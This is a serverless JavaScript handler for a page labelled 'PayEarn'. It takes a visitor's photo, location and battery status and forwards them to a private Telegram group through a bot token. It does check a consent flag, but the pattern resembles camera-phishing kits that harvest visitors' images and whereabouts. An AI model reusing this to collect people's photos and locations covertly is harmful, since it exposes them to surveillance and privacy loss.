
function json(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: {
      "Content-Type": "application/json",
      "Cache-Control": "no-store"
    }
  });
}

export async function onRequestPost({ request, env }) {
  if (request.method !== "POST") {
    return json({ error: "Method not allowed" }, 405);
  }

  const origin = request.headers.get("Origin");

  if (origin && new URL(origin).host !== new URL(request.url).host) {
    return json({ error: "Invalid request origin" }, 403);
  }

  const BOT_TOKEN = env.BOT_TOKEN;
  const GROUP_CHAT_ID = env.GROUP_CHAT_ID;

  if (!BOT_TOKEN || !GROUP_CHAT_ID) {
    return json({ error: "Bot configuration missing. Check EdgeOne variables." }, 500);
  }

  let body;

  try {
    body = await request.json();
  } catch {
    return json({ error: "Invalid JSON body" }, 400);
  }

  if (body.consent !== true || typeof body.photo !== "string") {
    return json({ error: "Send confirmation required" }, 400);
  }

  const match = body.photo.match(
    /^data:image\/jpeg;base64,([A-Za-z0-9+/=]+)$/
  );

  if (!match) {
    return json({ error: "Invalid JPEG photo" }, 400);
  }

  if (match[1].length > 2200000) {
    return json({ error: "Photo too large" }, 413);
  }

  try {
    const binary = atob(match[1]);
    const bytes = Uint8Array.from(binary, c => c.charCodeAt(0));

    const form = new FormData();
    form.append("chat_id", GROUP_CHAT_ID);
    form.append(
      "caption",
      "PayEarn visitor submission\n" +
      "Location: " + String(body.location || "Not shared").slice(0, 120) +
      "\nBattery: " + String(body.battery || "Unavailable").slice(0, 60)
    );
    form.append(
      "photo",
      new Blob([bytes], { type: "image/jpeg" }),
      "visitor-photo.jpg"
    );

    const response = await fetch(
      `https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`,
      {
        method: "POST",
        body: form
      }
    );

    const result = await response.json();

    if (!result.ok) {
      return json({
        error: "Telegram rejected the upload",
        telegram_description: result.description || "Unknown Telegram error",
        telegram_error_code: result.error_code || null
      }, 502);
    }

    return json({ ok: true, message: "Photo sent successfully" });

  } catch (error) {
    return json({
      error: "Server could not complete Telegram upload",
      details: String(error.message || error)
    }, 502);
  }
}
